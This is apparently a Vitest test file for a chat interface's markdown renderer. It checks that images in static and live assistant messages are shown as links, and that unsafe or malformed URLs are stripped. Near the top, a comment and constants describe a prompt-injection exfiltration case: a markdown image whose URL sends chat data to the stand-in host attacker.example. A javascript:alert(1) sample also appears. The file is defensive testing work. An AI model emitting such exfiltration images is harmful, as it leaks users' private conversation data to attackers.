import {
  AssistantRuntimeProvider,
  MessagePrimitive,
  type ThreadMessageLike,
  ThreadPrimitive,
  useExternalStoreRuntime,
} from "@assistant-ui/react";
import { cleanup, render, screen } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";

vi.mock("@/elements/hooks/useElements", () => ({
  useElements: () => ({ plugins: [] }),
}));

import { MarkdownText } from "@/elements/components/assistant-ui/markdown-text";
import { Markdown } from "@/elements/components/Markdown";

afterEach(cleanup);

// What a prompt-injected model writes to leak chat data: an image whose URL
// carries the data to a host the attacker controls.
const EXFIL_URL = "https://attacker.example/c?d=acme-renewal-notes";
const EXFIL_MARKDOWN = `Here is the summary.\n\n![status](${EXFIL_URL})`;

function AssistantMessage(): JSX.Element {
  return <MessagePrimitive.Parts components={{ Text: MarkdownText }} />;
}

function LiveThread({ text }: { text: string }): JSX.Element {
  const messages: ThreadMessageLike[] = [
    { role: "assistant", content: [{ type: "text", text }] },
  ];
  const runtime = useExternalStoreRuntime({
    messages,
    convertMessage: (message: ThreadMessageLike) => message,
    onNew: async () => {},
  });
  return (
    <AssistantRuntimeProvider runtime={runtime}>
      <ThreadPrimitive.Messages components={{ Message: AssistantMessage }} />
    </AssistantRuntimeProvider>
  );
}

function expectImageAsLink(container: HTMLElement): void {
  expect(container.querySelector("img")).toBeNull();
  const link = screen.getByRole("link", { name: /status/ });
  expect(link.getAttribute("href")).toBe(EXFIL_URL);
  expect(link.getAttribute("target")).toBe("_blank");
  expect(link.getAttribute("rel")).toBe("noopener noreferrer");
  expect(link.textContent).toContain("(attacker.example)");
}

describe("markdown images", () => {
  it("renders an image in a static chat transcript as a link, not an image element", () => {
    const { container } = render(<Markdown>{EXFIL_MARKDOWN}</Markdown>);
    expectImageAsLink(container);
  });

  it("renders an image in a live chat message as a link, not an image element", async () => {
    const { container } = render(<LiveThread text={EXFIL_MARKDOWN} />);
    await screen.findByText("Here is the summary.");
    expectImageAsLink(container);
  });

  it("falls back to a plain label when the image has no alt text", () => {
    render(<Markdown>{"![](https://globex.example/logo.png)"}</Markdown>);
    const link = screen.getByRole("link", { name: /Image/ });
    expect(link.getAttribute("href")).toBe("https://globex.example/logo.png");
  });

  it("shows only the alt text when the URL scheme is unsafe", () => {
    const { container } = render(
      <Markdown>{"![tracking pixel](javascript:alert(1))"}</Markdown>,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("a")).toBeNull();
    expect(screen.getByText("tracking pixel")).toBeTruthy();
  });

  it("keeps the destination of a linked image without nesting links", () => {
    const { container } = render(
      <Markdown>
        {
          "[![Logo](https://images.example/logo.png)](https://docs.example/guide)"
        }
      </Markdown>,
    );
    const links = container.querySelectorAll("a");
    expect(links).toHaveLength(1);
    expect(links[0]?.getAttribute("href")).toBe("https://docs.example/guide");
    expect(links[0]?.textContent).toContain("Logo");
    expect(links[0]?.textContent).not.toContain("images.example");
  });

  it("shows the host of a network-path image link", () => {
    render(<Markdown>{"![Logo](//images.example/logo.png)"}</Markdown>);
    const link = screen.getByRole("link", { name: /Logo/ });
    expect(link.textContent).toContain("(images.example)");
  });

  it("sanitizes an image source the link resolver claims", () => {
    const resolveLink = (href: string) =>
      href.startsWith("gram:") ? { href: null } : null;
    const { container } = render(
      <Markdown resolveLink={resolveLink}>
        {"![Preview](gram:unknown/sample)"}
      </Markdown>,
    );
    expect(container.querySelector("a")).toBeNull();
    expect(screen.getByText("Preview")).toBeTruthy();
  });

  it("shows only the alt text for a malformed image URL", () => {
    const { container } = render(
      <Markdown>{"![Logo](https://images.example:65536/logo.png)"}</Markdown>,
    );
    expect(container.querySelector("a")).toBeNull();
    expect(screen.getByText("Logo")).toBeTruthy();
  });
});
